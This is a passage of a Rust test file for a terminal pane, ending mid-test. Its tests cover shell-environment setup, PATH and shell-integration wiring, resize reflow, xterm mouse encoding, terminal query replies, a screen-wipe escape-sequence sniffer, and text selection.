//! The terminal pane's own tests, moved out of terminal.rs (#2062).

use super::*;

/// The zsh the shim tests drive, or an ANNOUNCED skip on a machine
/// without one (#52). CI provisions zsh, so the gate holds where it
/// matters; on a zsh-less dev box these tests must skip with a reason
/// — a hard spawn failure (or a silent `return`) makes "suite green"
/// ambiguous. Same convention as the cross-compile and PDF gates.
fn zsh_or_skip() -> Option<&'static str> {
    let zsh = "/bin/zsh";
    if std::path::Path::new(zsh).exists() {
        Some(zsh)
    } else {
        eprintln!("SKIPPED: {zsh} not installed on this machine");
        None
    }
}

fn fresh_term(cols: usize, rows: usize) -> Term<VoidListener> {
    let cfg = Config {
        scrolling_history: 1000,
        ..Config::default()
    };
    let size = TermSize::new(cols, rows);
    Term::new(cfg, &size, VoidListener::default())
}

fn feed(term: &mut Term<VoidListener>, bytes: &[u8]) {
    let mut p = Processor::<StdSyncHandler>::new();
    p.advance(term, bytes);
}

/// Every row of the model, scrollback first, trailing blanks trimmed.
fn all_rows(term: &Term<VoidListener>) -> Vec<String> {
    (term.grid().topmost_line().0..term.screen_lines() as i32)
        .map(|l| row_text_and_cols(term, l).0.trim_end().to_string())
        .collect()
}

fn resize_to(term: &mut Term<VoidListener>, cols: usize) {
    resize_term(term, TermSize::new(cols, 6));
}

const PANEL: [&str; 3] = [
    "╭──────────── Assistant ─────╮",
    "│ a reply laid out to fit 30 │",
    "╰────────────────────────────╯",
];

/// [`PANEL`] clipped to 12 columns.
const PANEL_AT_12: [&str; 3] = ["╭───────────", "│ a reply la", "╰───────────"];

/// A 30-column pane showing [`PANEL`], then `after`.
fn panel_then(after: &str) -> Term<VoidListener> {
    let mut term = fresh_term(30, 6);
    let bytes = format!("{}\r\n{after}", PANEL.join("\r\n"));
    feed(&mut term, bytes.as_bytes());
    term
}

/// Drive a PtyTerminal's grid directly: parse `bytes` into its term as
/// if the child had printed them. The child (`sleep`) stays silent, so
/// the grid is exactly what the test painted.
fn feed_pty(t: &PtyTerminal, bytes: &[u8]) {
    let mut p = Processor::<StdSyncHandler>::new();
    let mut term = t.term.lock();
    p.advance(&mut *term, bytes);
    t.pty_output_bytes
        .fetch_add(bytes.len().max(1) as u64, Ordering::Relaxed);
}

fn quiet_pty() -> (tempfile::TempDir, PtyTerminal) {
    let tmp = tempfile::tempdir().unwrap();
    let t = PtyTerminal::new_running("/bin/sleep", &[String::from("30")], tmp.path()).unwrap();
    (tmp, t)
}

/// Poll `grid_lines` until a predicate matches or 4s elapse.
fn wait_for_grid<F: Fn(&[String]) -> bool>(term: &PtyTerminal, pred: F) -> Vec<String> {
    let mut waited_ms = 0u32;
    loop {
        let (lines, _top) = term.grid_lines();
        if pred(&lines) {
            return lines;
        }
        assert!(
            waited_ms < 4000,
            "expected output never reached the grid; grid was: {lines:?}"
        );
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited_ms += 20;
    }
}

/// Encode a 1x1 red PNG and its standard base64 payload for OSC 1337 tests.
fn tiny_png_b64() -> (Vec<u8>, String) {
    use base64::Engine;
    let mut png_buf = Vec::new();
    image::RgbaImage::from_pixel(1, 1, image::Rgba([255, 0, 0, 255]))
        .write_to(
            &mut std::io::Cursor::new(&mut png_buf),
            image::ImageFormat::Png,
        )
        .expect("encode test png");
    let b64 = base64::engine::general_purpose::STANDARD.encode(&png_buf);
    (png_buf, b64)
}

/// Build a mark stream from the old `(kind, line, col, dur)` shape,
/// numbering ids by position. The fixtures below care about pairing, not
/// identity, so an id per row keeps them readable while still exercising
/// the id path.
fn views(
    marks: &[(
        crate::shell_integration::OscEvent,
        i32,
        usize,
        Option<std::time::Duration>,
    )],
) -> Vec<MarkView> {
    marks
        .iter()
        .enumerate()
        .map(|(i, (kind, line, col, dur))| MarkView {
            id: i as u64 + 1,
            kind: kind.clone(),
            line: *line,
            col: *col,
            dur: *dur,
            authenticated: true,
        })
        .collect()
}

/// Spawn a pane whose "shell" is a script holding the tty foreground
/// group with a job-control child — the rc-startup state the #94 flake
/// caught `change_workspace_root` in. Returns the pane after the child
/// has taken the foreground (bounded wait, asserted).
fn startup_owned_pane(tmp: &tempfile::TempDir) -> PtyTerminal {
    let script = tmp.path().join("slow-startup.sh");
    std::fs::write(&script, "#!/bin/bash\nset -m\nsleep 30\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let mut term = PtyTerminal::new_running(script.to_str().unwrap(), &[], tmp.path()).unwrap();
    term.act_as_shell_for_test();
    let mut waited = 0u32;
    while waited < 4000 && term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(
        !term.foreground_is_shell(),
        "precondition: the startup child must own the foreground group"
    );
    term
}

/// A pane host for `argv` on a socket in `dir`, served on a thread.
#[cfg(target_os = "linux")]
fn serve_pane(
    dir: &std::path::Path,
    argv: &[&str],
) -> (std::path::PathBuf, std::thread::JoinHandle<Result<i32>>) {
    let spec = crate::pane_host::PaneSpec {
        socket: dir.join("pane.sock"),
        cwd: Some(dir.to_path_buf()),
        env: vec![(String::from("TERM"), String::from("xterm-256color"))],
        cols: 80,
        rows: 24,
        argv: argv.iter().map(|a| a.to_string()).collect(),
    };
    let socket = spec.socket.clone();
    let host = std::thread::spawn(move || crate::pane_host::serve(&spec));
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while !crate::session::is_alive(&socket) {
        assert!(
            std::time::Instant::now() < deadline,
            "the host never listened"
        );
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    (socket, host)
}

/// A bash new enough for `$ENV` + `--posix` injection (>= 4.4), for the
/// e2e tests: Homebrew/Linux bash qualifies, macOS's system 3.2 not.
fn modern_bash() -> Option<&'static str> {
    ["/opt/homebrew/bin/bash", "/usr/local/bin/bash", "/bin/bash"]
        .into_iter()
        .find(|b| bash_env_injection_supported(b))
}

/// A fish binary for the e2e: common install paths, then `$PATH`.
/// Absent on plain macOS (skips), present on Linux boxes and via nix.
fn find_fish() -> Option<String> {
    let fixed = [
        "/opt/homebrew/bin/fish",
        "/usr/local/bin/fish",
        "/usr/bin/fish",
    ];
    if let Some(f) = fixed.iter().find(|f| std::path::Path::new(f).exists()) {
        return Some((*f).to_string());
    }
    let path = std::env::var("PATH").ok()?;
    path.split(':')
        .map(|d| std::path::Path::new(d).join("fish"))
        .find(|p| p.is_file())
        .map(|p| p.display().to_string())
}

/// A pane bin linking to a stand-in for the running croft, and another
/// dir whose `croft` a user rc puts first on PATH (#1854). Each prints
/// which one it is.
struct TwoCrofts {
    _tmp: tempfile::TempDir,
    pane_bin: std::path::PathBuf,
    other_dir: std::path::PathBuf,
}

fn two_crofts() -> TwoCrofts {
    use std::os::unix::fs::PermissionsExt;
    let tmp = tempfile::tempdir().unwrap();
    let script = |path: &std::path::Path, name: &str| {
        std::fs::write(path, format!("#!/bin/sh\necho CROFT_IS={name}\n")).unwrap();
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
    };
    let running = tmp.path().join("running-croft");
    script(&running, "running");
    let other_dir = tmp.path().join("other");
    std::fs::create_dir(&other_dir).unwrap();
    script(&other_dir.join("croft"), "other");
    let pane_bin =
        crate::shell_integration::ensure_pane_bin(&tmp.path().join("cache"), &running).unwrap();
    TwoCrofts {
        _tmp: tmp,
        pane_bin,
        other_dir,
    }
}

/// Type `input`; the rest of the first line on screen starting `prefix`.
fn pane_answer(term: &mut PtyTerminal, input: &[u8], prefix: &str) -> String {
    term.write_input(input);
    let answer = || {
        term.grid_lines()
            .0
            .iter()
            .find_map(|l| l.trim().strip_prefix(prefix).map(str::to_string))
    };
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1000),
        &format!("an answer to {:?}", String::from_utf8_lossy(input)),
        || answer().is_some(),
    );
    answer().unwrap()
}

/// Type `croft` at the pane's first prompt; the name of the croft that ran.
fn croft_that_answers(term: &mut PtyTerminal) -> String {
    // Text on screen, not a prompt mark, so a shell croft does not
    // integrate is waited for too.
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1000),
        "the shell's first prompt",
        || term.grid_lines().0.iter().any(|l| !l.trim().is_empty()),
    );
    pane_answer(term, b"croft\r", "CROFT_IS=")
}

/// A zsh login pane whose user `file` prepends the dir holding the other
/// croft, with the pane bin when `pane_bin`.
fn zsh_login_pane(
    crofts: &TwoCrofts,
    home: &std::path::Path,
    cfg_dir: &std::path::Path,
    file: &str,
    pane_bin: bool,
) -> Option<PtyTerminal> {
    let zsh = zsh_or_skip()?;
    std::fs::write(
        home.join(file),
        format!("export PATH=\"{}:$PATH\"\n", crofts.other_dir.display()),
    )
    .unwrap();
    let shim = crate::shell_integration::ensure_zsh_shim(cfg_dir).unwrap();
    let mut cmd = CommandBuilder::new(zsh);
    cmd.arg("-l");
    cmd.arg("-i");
    cmd.cwd(home);
    cmd.env("HOME", home);
    cmd.env("ZDOTDIR", &shim);
    cmd.env("CROFT_USER_ZDOTDIR", home);
    apply_pane_bin(&mut cmd, pane_bin.then_some(crofts.pane_bin.as_path()));
    Some(PtyTerminal::spawn_with(cmd, None).unwrap())
}

/// Run `script` under `/bin/sh` in a pane and return the first `n`
/// commands its marks finish.
fn finished_commands(script: &str, n: usize) -> Vec<FinishedCommand> {
    let tmp = tempfile::tempdir().unwrap();
    let term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    let mut finished = Vec::new();
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1500),
        "the script's 133;D marks",
        || {
            finished.extend(term.drain_finished_commands());
            finished.len() >= n
        },
    );
    finished
}

/// The `printf` formats fish runs in `func` of croft's fish hooks, in
/// order, rewritten for `/bin/sh`'s printf (which spells ESC `\033`).
fn fish_hook_printfs(script: &str, func: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut lines = script.lines();
    let Some(head) = lines.find(|l| {
        l.trim_start().starts_with(&format!("function {func} "))
            || l.trim() == format!("function {func}")
    }) else {
        return out;
    };
    let indent = head.len() - head.trim_start().len();
    for line in lines {
        let t = line.trim_start();
        if t == "end" && line.len() - t.len() == indent {
            break;
        }
        if let Some(rest) = t.strip_prefix("printf '") {
            let fmt = &rest[..rest.find('\'').unwrap()];
            out.push(fmt.replace("\\e", "\\033"));
        }
    }
    out
}

// =========================================================================
// Pure shell_env, navigation, resize, wire encoding, sniffer & selection
// =========================================================================

/// Pure `shell_env` helpers: replaced-binary resolution, login-shell flags,
/// `/etc/shells` parsing, and UTF-8 `LC_CTYPE`/`LC_ALL` fallback.
#[test]
fn shell_env_discovery_invocation_and_locale_helpers() {
    let dir = tempfile::tempdir().unwrap();
    let bin = dir.path().join("croft");
    std::fs::write(&bin, b"").unwrap();
    let deleted = std::path::PathBuf::from(format!("{} (deleted)", bin.display()));
    assert_eq!(live_exe(deleted), Some(bin.clone()));
    assert_eq!(live_exe(bin.clone()), Some(bin));
    assert_eq!(live_exe(dir.path().join("gone (deleted)")), None);

    let login_cases: &[(&str, &[&str])] = &[
        ("/bin/zsh", &["-l"]),
        ("/bin/bash", &["-l"]),
        ("/usr/local/bin/fish", &["-l"]),
        ("/bin/ksh", &["-l"]),
        ("/usr/bin/tcsh", &["-l"]),
        ("/opt/exotic/myshell", &[]),
    ];
    for &(path, want_args) in login_cases {
        let (program, args) = interactive_shell_invocation(path);
        assert_eq!(program, path);
        assert_eq!(args.as_slice(), want_args, "shell invocation for {path}");
    }

    let shells =
        "# /etc/shells\n/bin/zsh\n/bin/bash\n/usr/local/bin/bash\n\nnot-a-path\n/usr/bin/fish\n";
    let parsed = parse_shells(shells);
    let bases: Vec<&str> = parsed.iter().map(|(_, b)| b.as_str()).collect();
    assert_eq!(
        bases,
        ["zsh", "bash", "fish"],
        "comments/blanks/non-paths skipped, basenames deduped"
    );
    assert_eq!(parsed[0].0, "/bin/zsh", "full path retained");

    struct CtypeCase {
        label: &'static str,
        lc_all: Option<&'static str>,
        lc_ctype: Option<&'static str>,
        lang: Option<&'static str>,
        want: Option<(&'static str, &'static str)>,
    }
    let ctype_cases = [
        CtypeCase {
            label: "macos ssh UTF-8",
            lc_all: None,
            lc_ctype: Some("UTF-8"),
            lang: None,
            want: Some(("LC_CTYPE", "C.UTF-8")),
        },
        CtypeCase {
            label: "no locale",
            lc_all: None,
            lc_ctype: None,
            lang: None,
            want: Some(("LC_CTYPE", "C.UTF-8")),
        },
        CtypeCase {
            label: "C lang",
            lc_all: None,
            lc_ctype: None,
            lang: Some("C"),
            want: Some(("LC_CTYPE", "C.UTF-8")),
        },
        CtypeCase {
            label: "bare UTF-8 LC_ALL",
            lc_all: Some("UTF-8"),
            lc_ctype: None,
            lang: None,
            want: Some(("LC_ALL", "C.UTF-8")),
        },
        CtypeCase {
            label: "already UTF-8 LANG",
            lc_all: None,
            lc_ctype: None,
            lang: Some("en_US.UTF-8"),
            want: None,
        },
        CtypeCase {
            label: "utf8@euro LC_CTYPE",
            lc_all: None,
            lc_ctype: Some("de_DE.utf8@euro"),
            lang: None,
            want: None,
        },
        CtypeCase {
            label: "pinned POSIX LC_ALL",
            lc_all: Some("POSIX"),
            lc_ctype: None,
            lang: None,
            want: None,
        },
    ];
    for c in ctype_cases {
        assert_eq!(
            utf8_ctype_fix(
                c.lc_all.map(str::to_string),
                c.lc_ctype.map(str::to_string),
                c.lang.map(str::to_string),
            ),
            c.want,
            "{}",
            c.label
        );
    }
}

/// CommandBuilder env wiring: pane-bin PATH precedence/cleanup and
/// shell-integration argv/env selection across modern bash, bash 3.2, zsh,
/// fish, and dash.
#[test]
fn shell_env_command_builder_integration_and_pane_bin() {
    // Pane bin prepends, drops inherited outer bin when None, and leaves unset PATH alone.
    let mut cmd = CommandBuilder::new("/bin/sh");
    cmd.env("PATH", "/opt/homebrew/bin:/pane-bin:/usr/bin");
    apply_pane_bin(&mut cmd, Some(std::path::Path::new("/pane-bin")));
    assert_eq!(
        cmd.get_env("PATH"),
        Some(std::ffi::OsStr::new("/pane-bin:/opt/homebrew/bin:/usr/bin"))
    );
    assert_eq!(
        cmd.get_env(crate::shell_integration::PANE_BIN_ENV),
        Some(std::ffi::OsStr::new("/pane-bin"))
    );

    let mut cmd = CommandBuilder::new("/bin/sh");
    cmd.env("PATH", "/outer-pane-bin:/usr/bin");
    cmd.env(crate::shell_integration::PANE_BIN_ENV, "/outer-pane-bin");
    apply_pane_bin(&mut cmd, None);
    assert_eq!(cmd.get_env(crate::shell_integration::PANE_BIN_ENV), None);
    assert_eq!(cmd.get_env("PATH"), Some(std::ffi::OsStr::new("/usr/bin")));

    let mut cmd = CommandBuilder::new("/bin/sh");
    cmd.env_remove("PATH");
    apply_pane_bin(&mut cmd, Some(std::path::Path::new("/pane-bin")));
    assert_eq!(cmd.get_env("PATH"), None);
    assert_eq!(
        cmd.get_env(crate::shell_integration::PANE_BIN_ENV),
        Some(std::ffi::OsStr::new("/pane-bin"))
    );

    // Shell integration argv selection & bash version floor (>= 4.4).
    for (ver, want) in [
        ("3.2", false),
        ("4.3", false),
        ("garbage", false),
        ("4.4", true),
        ("5.2", true),
        ("10.0", true),
    ] {
        assert_eq!(parse_bash_version_supported(ver), want, "version {ver}");
    }
    let login = || vec!["-l".to_string()];
    let cfg = tempfile::tempdir().unwrap();
    if let Some(bash) = modern_bash() {
        let mut cmd = CommandBuilder::new(bash);
        assert_eq!(
            apply_shell_integration_env(&mut cmd, bash, cfg.path(), login()),
            ["--posix", "-l"]
        );
    }
    if std::path::Path::new("/bin/bash").exists() && !bash_env_injection_supported("/bin/bash") {
        // Below 4.4 (macOS system bash 3.2): shim via `--rcfile`, replaying
        // login files only when launched as a login shell.
        let shim = crate::shell_integration::ensure_bash_shim(cfg.path()).unwrap();
        let shim_str = shim.display().to_string();
        let rcfile = ["--rcfile", shim_str.as_str()];
        let mut cmd = CommandBuilder::new("/bin/bash");
        assert_eq!(
            apply_shell_integration_env(&mut cmd, "/bin/bash", cfg.path(), Vec::new()),
            rcfile
        );
        assert_eq!(cmd.get_env("CROFT_BASH_LOGIN"), None);
        let mut cmd = CommandBuilder::new("/bin/bash");
        assert_eq!(
            apply_shell_integration_env(&mut cmd, "/bin/bash", cfg.path(), login()),
            rcfile,
            "bash 3.2 must take the shim as its rcfile, without posix injection"
        );
        assert_eq!(
            cmd.get_env("CROFT_BASH_LOGIN"),
            Some(std::ffi::OsStr::new("1"))
        );
    }
    for shell in ["/bin/zsh", "/usr/bin/fish", "/bin/dash"] {
        let mut cmd = CommandBuilder::new(shell);
        assert_eq!(
            apply_shell_integration_env(&mut cmd, shell, cfg.path(), login()),
            login(),
            "{shell} must not gain args"
        );
    }
}

/// Viewport scroll centering/clamping and previous/next prompt-jump selection.
#[test]
fn scroll_and_prompt_jump_navigation_math() {
    for (label, rows, max_off, target, want) in [
        ("center scrollback match", 24, 100, -80, 92),
        ("clamp live screen to 0", 24, 100, 20, 0),
        ("clamp deeper than scrollback", 24, 100, -200, 100),
        ("no scrollback stays pinned", 24, 0, -5, 0),
    ] {
        assert_eq!(
            scroll_offset_for_line(rows, max_off, target),
            want,
            "{label}"
        );
    }

    let prompts = [-30, -12, 0];
    for (from, next, want) in [
        (0, false, Some(-12)),
        (-12, false, Some(-30)),
        (-30, false, None),
        (-30, true, Some(-12)),
        (-12, true, Some(0)),
        (0, true, None),
    ] {
        assert_eq!(
            pick_prompt_jump(&prompts, from, next),
            want,
            "from={from} next={next}"
        );
    }
}

/// Resize reflows soft-wrapped and cursor lines (both via `Term::resize` and
/// `resize_term`), while clipping fixed-width panels and restoring cut cells
/// across scrollback, rewrites, wide chars, and height drops (#1857).
#[test]
fn resize_reflows_text_and_clips_fixed_width_panels() {
    // Engine-level soft-reflow via alacritty's Term::resize.
    let mut term = fresh_term(30, 5);
    feed(&mut term, b"abcdefghijklmnopqrstuvwxyz1234\r\n");
    term.resize(TermSize::new(10, 5));
    let narrowed = all_rows(&term).concat();
    assert!(
        narrowed.contains("abcdefghijklmnopqrstuvwxyz1234"),
        "text must survive a narrowing resize by reflowing: {narrowed:?}"
    );
    term.resize(TermSize::new(40, 5));
    let joined = all_rows(&term);
    assert!(
        joined
            .iter()
            .any(|r| r.contains("abcdefghijklmnopqrstuvwxyz1234")),
        "widening must re-join the reflowed rows: {joined:?}"
    );

    // Soft-wrapped lines and the cursor row still reflow through `resize_term`.
    let (long, typed) = (
        "abcdefghijklmnopqrstuvwxyz0123456789",
        "$ echo 0123456789abc",
    );
    let mut term = fresh_term(30, 6);
    feed(&mut term, format!("{long}\r\n{typed}").as_bytes());
    resize_to(&mut term, 10);
    assert_eq!(all_rows(&term).concat(), format!("{long}{typed}"));
    resize_to(&mut term, 40);
    assert_eq!(all_rows(&term)[..2], [long, typed]);

    // Fixed-width panel clips cleanly and restores across intermediate widths (#1857).
    let mut term = panel_then("$ ");
    resize_to(&mut term, 12);
    let rows = all_rows(&term);
    assert_eq!(rows[..3], PANEL_AT_12, "{rows:?}");
    assert_eq!(rows[3], "$");
    for cols in [8, 20, 30] {
        resize_to(&mut term, cols);
    }
    assert_eq!(all_rows(&term)[..3], PANEL, "{:?}", all_rows(&term));

    // Cut cells ride the row into scrollback and return when widened.
    let mut term = panel_then("");
    resize_to(&mut term, 12);
    feed(&mut term, b"1\r\n2\r\n3\r\n4\r\n5\r\n6\r\n$ ");
    assert_eq!(
        all_rows(&term)[..4],
        [PANEL_AT_12[0], PANEL_AT_12[1], PANEL_AT_12[2], "1"]
    );
    resize_to(&mut term, 30);
    assert_eq!(all_rows(&term)[..3], PANEL);

    // Rewriting a clipped row drops its saved cut tail.
    let mut term = panel_then("$ ");
    resize_to(&mut term, 12);
    feed(&mut term, b"\x1b[2;1H\x1b[2Knew\x1b[4;3H");
    resize_to(&mut term, 30);
    assert_eq!(all_rows(&term)[..3], [PANEL[0], "new", PANEL[2]]);

    // A wide char straddling the new right edge is cut whole and comes back whole.
    let wide_row = "123456789日本 and the rest";
    let mut term = fresh_term(30, 6);
    feed(&mut term, format!("{wide_row}\r\n").as_bytes());
    resize_to(&mut term, 10);
    assert_eq!(all_rows(&term)[..2], ["123456789", ""]);
    resize_to(&mut term, 30);
    assert_eq!(all_rows(&term)[0], wide_row);

    // A shorter pane drops rows below the cursor along with their cut cells.
    let mut term = fresh_term(30, 6);
    let bytes = format!(
        "1\r\n{}\r\n$ \r\na row below the cursor\x1b[5;3H",
        PANEL.join("\r\n")
    );
    feed(&mut term, bytes.as_bytes());
    resize_term(&mut term, TermSize::new(12, 3));
    assert_eq!(
        all_rows(&term),
        ["1", PANEL_AT_12[0], PANEL_AT_12[1], PANEL_AT_12[2], "$"]
    );
    resize_to(&mut term, 30);
    let rows = all_rows(&term);
    assert_eq!(
        rows[..5],
        ["1", PANEL[0], PANEL[1], PANEL[2], "$"],
        "{rows:?}"
    );
    assert!(rows[5..].iter().all(String::is_empty), "{rows:?}");
}

#[test]
fn mouse_report_encoding_matches_the_xterm_wire_format() {
    struct Case {
        label: &'static str,
        sgr: bool,
        button: MouseButtonKind,
        action: MouseAction,
        col: u16,
        row: u16,
        mods: MouseMods,
        want: &'static [u8],
    }
    let none = MouseMods::default();
    let shift = MouseMods {
        shift: true,
        ..MouseMods::default()
    };
    let cases = [
        Case {
            label: "sgr left press",
            sgr: true,
            button: MouseButtonKind::Left,
            action: MouseAction::Press,
            col: 0,
            row: 0,
            mods: none,
            want: b"\x1b[<0;1;1M",
        },
        Case {
            label: "sgr left release",
            sgr: true,
            button: MouseButtonKind::Left,
            action: MouseAction::Release,
            col: 4,
            row: 2,
            mods: none,
            want: b"\x1b[<0;5;3m",
        },
        Case {
            label: "sgr wheel down",
            sgr: true,
            button: MouseButtonKind::WheelDown,
            action: MouseAction::Press,
            col: 9,
            row: 9,
            mods: none,
            want: b"\x1b[<65;10;10M",
        },
        Case {
            label: "sgr shift motion",
            sgr: true,
            button: MouseButtonKind::Left,
            action: MouseAction::Motion,
            col: 0,
            row: 0,
            mods: shift,
            want: b"\x1b[<36;1;1M",
        },
        Case {
            label: "x10 left press",
            sgr: false,
            button: MouseButtonKind::Left,
            action: MouseAction::Press,
            col: 0,
            row: 0,
            mods: none,
            want: &[0x1b, b'[', b'M', 32, 33, 33],
        },
        Case {
            label: "x10 left release",
            sgr: false,
            button: MouseButtonKind::Left,
            action: MouseAction::Release,
            col: 0,
            row: 0,
            mods: none,
            want: &[0x1b, b'[', b'M', 35, 33, 33],
        },
    ];
    for c in cases {
        assert_eq!(
            encode_mouse_report(c.sgr, c.button, c.action, c.col, c.row, c.mods),
            c.want,
            "{}",
            c.label
        );
    }
}

/// DSR (`ESC[6n`) and CSI 18 t (`ESC[18t`) queries round-trip through
/// `VoidListener`'s response channel with live cursor and grid geometry.
#[test]
fn terminal_queries_reply_on_pty_response_channel() {
    let (tx, rx) = std::sync::mpsc::channel::<String>();
    let listener = VoidListener {
        pty_response_tx: Some(tx),
        size: Some(Arc::new(std::sync::Mutex::new((120u16, 40u16)))),
        bell: None,
        clipboard: None,
    };
    let mut term = Term::new(Config::default(), &TermSize::new(120, 40), listener);
    let mut processor = Processor::<StdSyncHandler>::new();

    for (label, query, expected) in [
        ("DSR cursor position", b"\x1b[6n".as_slice(), "\x1b[1;1R"),
        (
            "CSI 18 t text area size",
            b"\x1b[18t".as_slice(),
            "\x1b[8;40;120t",
        ),
    ] {
        processor.advance(&mut term, query);
        let response = rx
            .recv_timeout(std::time::Duration::from_millis(500))
            .unwrap_or_else(|_| panic!("{label} must produce a reply"));
        assert_eq!(response, expected, "{label}");
    }
}

/// `WipeSniffer` reports exact end offsets across split reads (#876) and
/// handles cancelled CSI, leading zeros, >64-byte DECSETs, and C0 controls
/// without missing wipes or alt-screen transitions (#1168).
#[test]
fn wipe_sniffer_tracks_offsets_alt_screen_and_cancelled_csi() {
    let mut w = WipeSniffer::default();
    assert_eq!(
        w.scan(b"ab\x1b[2J\x1b[3", false),
        [Wipe {
            end: 6,
            screen: true,
            hist: false
        }]
    );
    assert_eq!(
        w.scan(b"Jx\x1b", false),
        [Wipe {
            end: 1,
            screen: false,
            hist: true
        }]
    );
    assert_eq!(
        w.scan(b"c", false),
        [Wipe {
            end: 1,
            screen: true,
            hist: true
        }]
    );

    // ESC inside an incomplete CSI does not swallow a trailing ED 3.
    let mut w = WipeSniffer::default();
    assert!(
        w.scan(b"\x1b[12\x1b[3J", false).iter().any(|w| w.hist),
        "ESC-in-CSI swallowed the scrollback wipe"
    );
    // CAN aborts so the alt entry after it hides the alt-screen ED 2.
    let mut w = WipeSniffer::default();
    assert!(
        w.scan(b"\x1b[\x18\x1b[?1049h\x1b[2J", false).is_empty(),
        "CAN-cancelled CSI hid the alt entry from the sniffer"
    );
    // Leading-zero DECSET and ED 2 (#1168).
    let mut w = WipeSniffer::default();
    let wipes = w.scan(b"\x1b[?01049h\x1b[2J\x1b[?01049l\x1b[02J", false);
    assert_eq!(wipes.len(), 1);
    assert!(wipes[0].screen && !wipes[0].hist);

    // >64-byte leading-zero DECSET split across reads keeps alt tracking.
    let mut w = WipeSniffer::default();
    let mut part1 = b"\x1b[?".to_vec();
    part1.extend_from_slice(&[b'0'; 65]);
    assert!(w.scan(&part1, false).is_empty());
    assert!(
        w.scan(b"1049h\x1b[3J", false).is_empty(),
        "long split DECSET must keep alt tracking across reads"
    );

    // Executable C0 control (BEL) inside a DECSET does not break mode parsing.
    let mut w = WipeSniffer::default();
    assert!(
        w.scan(b"\x1b[?1049;1\x07h\x1b[2J\x1b[?1049l", false)
            .is_empty(),
        "BEL inside DECSET must still enter alt screen"
    );
}

/// Linear and rectangular selection normalisation, `has_area`, cell hit-testing,
/// and block rectangle extraction.
#[test]
fn selection_geometry_and_block_selection() {
    assert_eq!(
        Selection {
            anchor: (5, 4),
            head: (2, 1),
            block: false,
        }
        .normalised(),
        (2, 1, 5, 4)
    );
    assert_eq!(
        Selection {
            anchor: (3, 9),
            head: (3, 2),
            block: false,
        }
        .normalised(),
        (3, 2, 3, 9)
    );
    assert!(!Selection::new(2, 5).has_area());
    assert!(
        Selection {
            anchor: (2, 5),
            head: (2, 6),
            block: false,
        }
        .has_area()
    );

    // Single-row hit testing: (2, 3)..=(2, 7).
    for (r, c, inside) in [
        (2, 5, true),
        (2, 2, false),
        (2, 8, false),
        (1, 5, false),
        (3, 5, false),
    ] {
        assert_eq!(
            cell_in_selection(r, c, 2, 3, 2, 7),
            inside,
            "single ({r},{c})"
        );
    }
    // Multi-row hit testing: (1, 5)..=(3, 2).
    for (r, c, inside) in [
        (1, 4, false),
        (1, 5, true),
        (1, 9, true),
        (2, 0, true),
        (2, 9, true),
        (3, 2, true),
        (3, 3, false),
        (4, 0, false),
    ] {
        assert_eq!(
            cell_in_selection(r, c, 1, 5, 3, 2),
            inside,
            "multi ({r},{c})"
        );
    }

    // Rectangular block selection normalises row/col independently and extracts a column slice.
    let mut term = fresh_term(20, 5);
    feed(&mut term, b"alpha1\r\nbravo2\r\ncharlie3\r\n");
    let sel = Selection {
        anchor: (2, 3),
        head: (0, 1),
        block: true,
    };
    let (rl, cl, rh, ch) = sel.block_bounds();
    assert_eq!((rl, cl, rh, ch), (0, 1, 2, 3));
    for (r, c, inside) in [(1, 2, true), (1, 0, false), (1, 4, false), (3, 2, false)] {
        assert_eq!(
            cell_in_block_selection(r, c, rl, cl, rh, ch),
            inside,
            "block ({r},{c})"
        );
    }
    assert_eq!(
        block_selection_text(&term, rl, cl as usize, rh, ch as usize),
        "lph\nrav\nhar",
        "a block selection copies the same column slice from every row"
    );
}

/// Double-click word selection covers alphanumeric + underscore runs, returns
/// `None` on whitespace, breaks at dots/hyphens, and honours `display_offset`
/// when scrolled into history.
#[test]
fn select_word_at_in_term_handles_words_boundaries_and_scrollback() {
    let mut t = fresh_term(40, 5);
    feed(&mut t, b"hello world foo_bar.baz");
    for (label, col, want) in [
        ("word pivot", 8, Some(((0, 6), (0, 10)))),
        ("whitespace pivot", 5, None),
        ("underscore stays in word", 14, Some(((0, 12), (0, 18)))),
        ("dot separates word", 21, Some(((0, 20), (0, 22)))),
    ] {
        assert_eq!(select_word_at_in_term(&t, 0, 0, col), want, "{label}");
    }

    let mut t = fresh_term(20, 3);
    feed(
        &mut t,
        b"scroll-A row\r\nscroll-B row\r\nscroll-C row\r\nlive-D row\r\nlive-E row\r\nlive-F row",
    );
    t.scroll_display(alacritty_terminal::grid::Scroll::Delta(2));
    let display_offset = t.grid().display_offset();
    assert_eq!(display_offset, 2);
    // Viewport row 0 at display_offset=2 is Line(-2) = "scroll-B row".
    assert_eq!(
        select_word_at_in_term(&t, display_offset, 0, 2),
        Some(((0, 0), (0, 5))),
        "double-click in scrollback must select 'scroll' up to the hyphen"
    );
}

/// `extract_selection_text` handles single-line, multi-line trailing-space
/// trimming, spaces at soft wraps, combining marks, and scroll-invariant
/// absolute coordinates spanning history into the live screen.
#[test]
fn extract_selection_text_handles_wraps_combining_and_scrollback() {
    let mut t = fresh_term(20, 5);
    feed(&mut t, b"hello world\r\nsecond line");
    assert_eq!(extract_selection_text(&t, 0, 6, 0, 10), "world");
    assert_eq!(extract_selection_text(&t, 0, 6, 1, 5), "world\nsecond");

    let mut t = fresh_term(10, 5);
    feed(&mut t, b"echo abcd efg");
    assert_eq!(extract_selection_text(&t, 0, 0, 1, 9), "echo abcd efg");

    let mut t = fresh_term(20, 5);
    feed(&mut t, "cafe\u{301}".as_bytes());
    assert_eq!(extract_selection_text(&t, 0, 0, 0, 19), "cafe\u{301}");

    let mut t = fresh_term(20, 3);
    feed(
        &mut t,
        b"scroll-A row\r\nscroll-B row\r\nscroll-C row\r\nlive-D row\r\nlive-E row\r\nlive-F row",
    );
